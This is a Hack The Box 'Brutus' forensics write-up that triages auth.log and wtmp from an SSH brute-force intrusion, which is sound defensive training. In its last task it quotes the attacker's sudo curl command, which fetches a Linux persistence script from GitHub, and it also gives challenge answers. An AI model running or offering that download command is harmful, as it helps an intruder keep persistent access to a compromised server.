> Sherlock 1 - Brutus (Very Easy)

# Writeup
> See `TLDR` section for solutions

Used `7z` to extract the `.zip` to a new `Brutus` folder:

```
7z x Brutus.zip -o./Brutus
```
>💡 and provide the password from HTB

We have two files:
* auth.log
* wtmp

### Task 1 
> Analyzing the auth.log, can you identify the IP address used by the attacker to carry out a brute force attack?

I just `more` the log file and found the `Invalid user` line, which contains an IP:
```
Mar  6 06:31:31 ip-172-31-35-28 sshd[2332]: Invalid user admin from 65.2.161.68 port 46444
```

### Task 2 
> The brute force attempts were successful, and the attacker gained access to an account on the server. What is the username of this account?

Manually parsing again, I find the following line:
```
Mar  6 06:31:40 ip-172-31-35-28 sshd[2411]: Accepted password for root from 65.2.161.68 port 34782 ssh2
```

### Task 3
> Can you identify the timestamp when the attacker manually logged in to the server to carry out their objectives?

To look at the `wtmp` file, we can use the `utmpdump` command:
```
$ utmpdump wtmp
```

A type 7 event is a user process event, and we see it is a root event from the malicious IP address, which occurs one second after the successful login in the `auth.log`

![image](https://github.com/JoeyTaubert/HackTheBox/assets/71150744/6c49ee36-5112-47d8-b8d1-ad3c5c1897cb)

### Task 4 
> SSH login sessions are tracked and assigned a session number upon login. What is the session number assigned to the attacker's session for the user account from Question 2?

I can grep the log for "`New session`" and I get 4 unique session IDs:

![image](https://github.com/JoeyTaubert/HackTheBox/assets/71150744/dcc9f12d-d1ba-4d59-8017-bfa2c5f6ffbf)

Based on the timestamps, `37` must be the session ID.

### Task 5 
> The attacker added a new user as part of their persistence strategy on the server and gave this new user account higher privileges. What is the name of this account?

We can see in the logs that a new user `cyberjunkie` was created, made apparent by a `groupadd` log:
```
more auth.log | grep "groupadd"
```
![image](https://github.com/JoeyTaubert/HackTheBox/assets/71150744/378b36a2-41a9-4a83-b841-c429db103a98)

### Task 6
> What is the MITRE ATT&CK sub-technique ID used for persistence?

Creation of a local account (T1136.001) is the persistence mechanism used.

### Task 7
> How long did the attacker's first SSH session last based on the previously confirmed authentication time and session ending within the auth.log? (seconds)

We already know the start time, so we just need to identify the logout event.

![image](https://github.com/JoeyTaubert/HackTheBox/assets/71150744/0829f166-6a06-4dd7-992d-0a202f0634f7)

We know the session started at `6:32:45`, and the session closing log is at `6:37:24`. This is `279` seconds.

### Task 8
> The attacker logged into their backdoor account and utilized their higher privileges to download a script. What is the full command executed using sudo?

Using the given info that `sudo` was used, we can grep for the answer:

![image](https://github.com/JoeyTaubert/HackTheBox/assets/71150744/bd5a1701-1f99-4c0d-b3c1-174fe37e2035)

![image](https://github.com/JoeyTaubert/HackTheBox/assets/71150744/a93b9e0c-f4ae-4ec6-91c1-8ced3a709767)

The command is `/usr/bin/curl https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh`

